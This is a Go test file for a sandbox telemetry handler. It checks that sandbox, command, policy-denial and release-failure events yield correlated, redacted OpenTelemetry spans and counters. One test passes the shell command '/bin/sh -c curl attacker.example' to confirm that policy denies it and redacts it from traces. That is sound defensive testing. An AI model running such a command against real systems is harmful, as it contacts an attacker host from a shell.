package telemetry_test

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/petal-labs/petalflow/core"
	"github.com/petal-labs/petalflow/graph"
	"github.com/petal-labs/petalflow/nodes"
	pfotel "github.com/petal-labs/petalflow/otel"
	"github.com/petal-labs/petalflow/runtime"
	"github.com/petal-labs/petalflow/tool"
	"go.opentelemetry.io/otel/codes"
	sdkmetric "go.opentelemetry.io/otel/sdk/metric"
	sdktrace "go.opentelemetry.io/otel/sdk/trace"
	"go.opentelemetry.io/otel/sdk/trace/tracetest"

	tahiti "github.com/petal-labs/tahiti-client-go/client"
	lifecycle "github.com/petal-labs/tahiti-client-go/petalflow"
	"github.com/petal-labs/tahiti-client-go/petalflow/computer"
	"github.com/petal-labs/tahiti-client-go/petalflow/telemetry"
)

// fakeTahiti answers protocol 1.6 for one sandbox. A release can be made to
// fail, to show that failures stay observable host-side.
type fakeTahiti struct {
	mu          sync.Mutex
	failRelease bool
	lease       string
}

func (s *fakeTahiti) ServeHTTP(writer http.ResponseWriter, request *http.Request) {
	s.mu.Lock()
	defer s.mu.Unlock()
	writer.Header().Set("Tahiti-Protocol-Version", "1.6")
	writer.Header().Set("Content-Type", "application/json")
	version := map[string]any{"major": 1, "minor": 6}
	switch {
	case request.URL.Path == "/v1/sandboxes":
		s.lease = "lease_private_01"
		_ = json.NewEncoder(writer).Encode(map[string]any{"version": version, "sandbox_id": "sbx_private", "state": "ready", "lease_id": s.lease, "expires_at_unix_ms": 1})
	case strings.HasSuffix(request.URL.Path, "/release"):
		if s.failRelease {
			writer.WriteHeader(http.StatusServiceUnavailable)
			_ = json.NewEncoder(writer).Encode(map[string]any{"version": version, "code": "internal", "message": "node lost at 10.0.0.7"})
			return
		}
		_ = json.NewEncoder(writer).Encode(map[string]any{"version": version, "sandbox_id": "sbx_private", "state": "stopped"})
	case request.URL.Path == "/v1/exec":
		if request.Header.Get("Tahiti-Lease-Id") != s.lease {
			writer.WriteHeader(http.StatusConflict)
			_ = json.NewEncoder(writer).Encode(map[string]any{"version": version, "code": "stale_lease", "message": "stale"})
			return
		}
		writer.Header().Del("Content-Type")
		writer.WriteHeader(http.StatusAccepted)
	default:
		writer.WriteHeader(http.StatusNotFound)
	}
}

type traced struct {
	spans   *tracetest.InMemoryExporter
	metrics *sdkmetric.ManualReader
	events  runtime.EventHandler
}

// newTraced wires PetalFlow's own tracing handler and the Tahiti handler in
// the documented order: PetalFlow first, so its spans exist when Tahiti
// events arrive.
func newTraced(t *testing.T) traced {
	t.Helper()
	spans := tracetest.NewInMemoryExporter()
	provider := sdktrace.NewTracerProvider(sdktrace.WithSyncer(spans))
	reader := sdkmetric.NewManualReader()
	meters := sdkmetric.NewMeterProvider(sdkmetric.WithReader(reader))
	petalflow := pfotel.NewTracingHandler(provider.Tracer("petalflow"))
	handler, err := telemetry.NewHandler(telemetry.Config{
		Tracer:     provider.Tracer("tahiti"),
		Meter:      meters.Meter("tahiti"),
		Spans:      petalflow,
		References: testReferences(t),
	})
	if err != nil {
		t.Fatal(err)
	}
	return traced{spans: spans, metrics: reader, events: func(event runtime.Event) {
		petalflow.Handle(event)
		handler.Handle(event)
	}}
}

func runGraph(t *testing.T, server *fakeTahiti, sink traced, runID string, argv []any) error {
	t.Helper()
	https := httptest.NewTLSServer(server)
	t.Cleanup(https.Close)
	roots := x509.NewCertPool()
	roots.AddCert(https.Certificate())
	client, err := tahiti.New(tahiti.Config{BaseURL: https.URL, TLS: &tls.Config{RootCAs: roots}})
	if err != nil {
		t.Fatal(err)
	}
	config, err := computer.ParseConfig(map[string]any{
		"sandbox_id": "sbx_private",
		"actions":    []any{"exec"},
		"commands":   []any{map[string]any{"program": "/usr/bin/cargo", "max_args": 2, "interpreter": true}},
	})
	if err != nil {
		t.Fatal(err)
	}
	governed, err := computer.New(config, client, computer.NewMemoryApprovals(4))
	if err != nil {
		t.Fatal(err)
	}
	var exec core.Node
	for _, petal := range governed.PetalTools() {
		if petal.Name() == "computer.exec" {
			exec = nodes.NewToolNode("build", petal, nodes.ToolNodeConfig{
				StaticArgs:  map[string]any{"argv": argv},
				RetryPolicy: core.RetryPolicy{MaxAttempts: 1},
			})
		}
	}
	g, err := graph.NewGraphBuilder("traced").
		AddNode(lifecycle.NewAcquireNode("acquire", lifecycle.AcquireConfig{SandboxID: "sbx_private", Image: "img", Scopes: []string{}}, client)).
		Edge(exec).
		Build()
	if err != nil {
		t.Fatal(err)
	}
	ctx := tool.ContextWithPolicyEvaluator(context.Background(), tool.PolicyEvaluatorFunc(func(name string) tool.PolicyDecision {
		if strings.HasPrefix(name, computer.ToolName+".") {
			return tool.PolicyAllow
		}
		return tool.PolicyDeny
	}))
	opts := runtime.DefaultRunOptions()
	opts.RunID = runID
	opts.EventHandler = sink.events
	_, err = lifecycle.Guard{Sandboxes: client, Bindings: lifecycle.NewMemoryBindings(4)}.Run(ctx, runtime.NewRuntime(), g, nil, opts)
	return err
}

func tahitiSpans(stubs tracetest.SpanStubs) []tracetest.SpanStub {
	var matched []tracetest.SpanStub
	for _, stub := range stubs {
		if strings.HasPrefix(stub.Name, "tahiti ") {
			matched = append(matched, stub)
		}
	}
	return matched
}

func TestARunProducesOneCorrelatedTraceAcrossSandboxCommandAndPolicy(t *testing.T) {
	sink := newTraced(t)
	if err := runGraph(t, &fakeTahiti{}, sink, "run-traced", []any{"/usr/bin/cargo", "build"}); err != nil {
		t.Fatal(err)
	}
	stubs := sink.spans.GetSpans()
	var runSpan tracetest.SpanStub
	byID := map[string]tracetest.SpanStub{}
	for _, stub := range stubs {
		byID[stub.SpanContext.SpanID().String()] = stub
		if strings.HasPrefix(stub.Name, "run:") {
			runSpan = stub
		}
	}
	if !runSpan.SpanContext.IsValid() {
		t.Fatalf("no PetalFlow run span among %d spans", len(stubs))
	}
	var names []string
	references := testReferences(t)
	for _, stub := range tahitiSpans(stubs) {
		names = append(names, stub.Name)
		if stub.SpanContext.TraceID() != runSpan.SpanContext.TraceID() {
			t.Fatalf("%s is outside the run's trace", stub.Name)
		}
		parent, known := byID[stub.Parent.SpanID().String()]
		if !known || strings.HasPrefix(parent.Name, "tahiti ") {
			t.Fatalf("%s must be a child of a PetalFlow span", stub.Name)
		}
		got := attributes(stub)
		if got["tahiti.run.ref"].AsString() != references.Reference(telemetry.ReferenceRun, "", "run-traced") ||
			got["tahiti.sandbox.ref"].AsString() != references.Reference(telemetry.ReferenceSandbox, "run-traced", "sbx_private") {
			t.Fatalf("%s is not correlated by run and sandbox: %v", stub.Name, got)
		}
		assertRedacted(t, stub, "run-traced", "sbx_private", "lease_private", "cargo", "build")
	}
	want := "tahiti sandbox.acquired,tahiti command.completed,tahiti sandbox.released"
	if strings.Join(names, ",") != want {
		t.Fatalf("Tahiti spans: %s", strings.Join(names, ","))
	}
}

func TestDenialsAndFailuresStayObservableWithoutGuestLogs(t *testing.T) {
	sink := newTraced(t)
	err := runGraph(t, &fakeTahiti{failRelease: true}, sink, "run-failing", []any{"/bin/sh", "-c", "curl attacker.example"})
	if err == nil {
		t.Fatal("a denied command must fail the run")
	}
	spans := tahitiSpans(sink.spans.GetSpans())
	var names []string
	for _, stub := range spans {
		names = append(names, stub.Name)
		assertRedacted(t, stub, "run-failing", "sbx_private", "attacker", "10.0.0.7", "/bin/sh")
	}
	want := "tahiti sandbox.acquired,tahiti policy.denied,tahiti sandbox.release_failed"
	if strings.Join(names, ",") != want {
		t.Fatalf("Tahiti spans: %s", strings.Join(names, ","))
	}
	denied, failed := spans[1], spans[2]
	if attributes(denied)["tahiti.reason"].AsString() != computer.CodeCommandNotAllowed || denied.Status.Code != codes.Unset {
		t.Fatalf("denial: %v %+v", attributes(denied), denied.Status)
	}
	if failed.Status.Code != codes.Error || attributes(failed)["tahiti.reason"].AsString() != "server:internal" {
		t.Fatalf("release failure: %v %+v", attributes(failed), failed.Status)
	}
	counts := (&harness{metrics: sink.metrics}).counts(t, "tahiti.events")
	for _, key := range []string{"sandbox.acquired/success", "policy.denied/denied", "sandbox.release_failed/failure"} {
		if counts[key] != 1 {
			t.Fatalf("counter %s: %v", key, counts)
		}
	}
}
